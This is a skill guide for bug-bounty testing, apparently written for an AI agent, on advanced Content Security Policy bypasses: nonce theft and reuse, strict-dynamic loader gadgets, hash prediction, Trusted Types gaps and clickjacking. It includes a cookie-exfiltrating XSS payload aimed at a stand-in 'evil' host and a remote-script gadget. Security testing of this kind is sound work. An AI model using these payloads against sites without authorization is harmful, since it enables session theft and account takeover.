---
name: csp-bypass-advanced
description: CSP advanced: nonce hijack, strict-dynamic, trusted types
version: 0.1.0
author: 0xzyd
license: MIT
platforms: [linux, macos, windows]
tags: [csp, content-security-policy, nonce, strict-dynamic, trusted-types, clickjacking, xss]
related_skills: [xss-deepdive, websocket-realtime, bug-bounty-reporting]
---

# CSP Bypass Advanced

## When to Use
- Basic per-header tricks (unsafe-inline, wildcard sources, missing script-src) failed or don't apply — the target runs a modern CSP with nonce or hash.
- You found an injection sink but script-src blocks it; need to weaponize via nonce reuse, strict-dynamic chains, or Trusted Types gaps.
- Audit phase of bug bounty on apps using report-only CSP or meta-tag CSP.

## Procedure
1. **Fingerprint the policy.** Capture CSP from `Content-Security-Policy` header AND `<meta http-equiv>` in HTML (meta CSP ignores report-uri and has different scope). Parse directives with `csp-evaluator` or `policy-analyzer`: `curl -sI https://target/ | grep -i security-policy`. Build a per-directive matrix: script-src, base-uri, form-action, object-src, worker-src, frame-ancestors, default-src. Note: missing `base-uri` → `<base href>` hijack of all relative script loads; missing `form-action` → CSRF/exfil via form POST; missing `object-src` under lax script-src → `<object data>` gadget; `worker-src` falling back to script-src may allow blob/data workers.
2. **Nonce hijack.** *Check:* does the nonce change per request? `for i in 1..5; curl -s https://target/ | grep nonce`. If static (long-cache CDN page, SPA template), reuse it from any cached response. If dynamic, hunt leaks: CSS attribute selectors exfiltrate the nonce character-by-character when CSP allows attacker CSS or inline `<style>` (`script-src 'nonce-X'` + `[nonce=X]` selectors or DOM traversal `script[nonce]`); DOM clobbering to read the nonce into an accessible name; brute via shared reverse proxy / varnish cache keyed differently per path. Reuse: `<script nonce="STOLEN">fetch('//evil/'+document.cookie)</script>` in the injection sink. *Check:* confirm the stolen nonce is accepted by replaying it in a fresh request context.
3. **strict-dynamic abuse.** 'strict-dynamic' propagates trust: any script loaded by a trusted script becomes an injector. *Check:* enumerate trusted loaders on the page — JSONP endpoints, `document.write`-based bundlers, `loadScript`/`getScript` utilities, Google Tag Manager, AngularJS, `eval`-backed template libs, dynamic `import()` chains (`import(/* webpackChunkName */ '...')`). Then inject `<script src="https://target/jsonp?callback=alert">` (same-origin loader calls it with trust) or `<script src="/cdn-cgi/...loader.js" data-config="//evil/x.js">` style gadget. With webpack: hijack the chunk URL via a DOM clobbered variable so `import()` pulls attacker JS. *Check:* the gadget's parameter reaches the loader unescaped.
4. **Hash-based CSP prediction.** *Check:* does the page inline predictable scripts? If hashes pin framework bootstraps and attacker controls any attribute/value in the DOM (e.g., `ng-` AngularJS attributes, or template rendering with user data), craft an inline payload whose content matches a known hash — or find the app's own inline script that takes attacker data (hash stays valid, content is attacker-controlled). Test: extract hashes `grep -o "sha[0-9]*-'[^']*'"`, then check whether any inlined script reflects user input.
5. **Trusted Types gaps.** *Check:* `require-trusted-types-for 'script'` present? Look for apps defining permissive policies: `TrustedTypes.createPolicy('default', {createHTML: s => s})` — override the default policy if you execute first, or abuse a shipped lax policy name (`createPolicy` of an existing name throws, so find apps that only create 'passthrough'/'default' lazily on attacker-triggered code paths). Exploit sinks TT doesn't cover: `innerHTML` via `DOMParser` (not TT-enforced in all engines), `eval`-adjacent paths, `setAttribute('src', ...)` on scripts (TT covers script src only via policy), `location`/navigation, `document.write` outside enforcement, and sink smuggling through `window.name` / postMessage. *Check:* in DevTools `trustedTypes.defaultPolicy` and per-policy createScript behaviors.
6. **Reporting & framing modes.** `Content-Security-Policy-Report-Only` = zero enforcement, scripts run freely — treat as full XSS surface, and the report-uri gives you a same-origin oracle (your payloads report back, confirming execution without a callback server). *Check:* `frame-ancestors` missing or allows parent domains → clickjacking chain; combine with a click-driven state change (settings change, OAuth confirm) reachable via double-framing or drag-based tricks; `frame-ancestors 'self'` still allows framing by sibling paths on the same origin — look for framing-prone gadget pages. CSP meta tag: report-uri silently ignored, enforcement only applies to documents that parsed it — check HTML-only injection scope.

## Pitfalls
- Nonce changes per response in most frameworks — only reuse from cached/CDN responses; verify cache-control headers first.
- 'strict-dynamic' makes allowlisted `src` hosts trusted-loaders only, NOT directly loadable by attacker markup — your injected `<script src=allowlisted>` will be blocked; you must ride a trusted loader.
- Hash bypass: whitespace and attribute quoting change the hash; browsers hash exact bytes.
- Trusted Types enforcement varies by browser version; Chrome ≥83 full, others partial — verify in the tested browser, not spec.
- `default-src` inheritance: check each directive explicitly — fallbacks may look open when script-src is tight.
- Report-only mode may apply only to some paths (staged rollout) — probe multiple routes.

## Verification (MANDATORY)
- Fresh reproduce: rerun the full chain in a clean incognito profile with cache disabled (nonce/cache bypasses are cache-state dependent), capture raw request/response of the final payload executing — raw output must show the injected script running or data exfil (or clickjack frame rendering with `frame-ancestors` bypass).
- Negative control: replay the identical payload with the policy's nonces/hashes removed (or against a CSP-enforced dummy page) — it must NOT execute; this proves the bypass depends on the claimed CSP weakness, not on a missing CSP or unrelated sink.
- 60s artifact check: within 60s of the run, inspect `ls -t ~/Downloads ~/payload_artifacts 2>/dev/null; ls -t /tmp | head -20` and the browser console log for stale artifacts from earlier sessions — anything suspicious or older-session output in frame means rerun clean before labeling.
- Verdict: CONFIRMED (bypass reproduced fresh, negative control blocked, artifacts clean) or REJECTED (delete the claim and artifact files immediately — do not ship a CSP write-up without a live bypass).

## Handoff
- xss-deepdive: sink identification and injection-point enumeration upstream of CSP work; hand over once a sink is found.
- websocket-realtime: ws:// wss:// endpoints are NOT covered by script-src — combine CSP bypass findings with WebSocket-originated exfil channels.
- bug-bounty-reporting: write up the confirmed bypass with full policy text, request/response evidence, and the negative-control result.
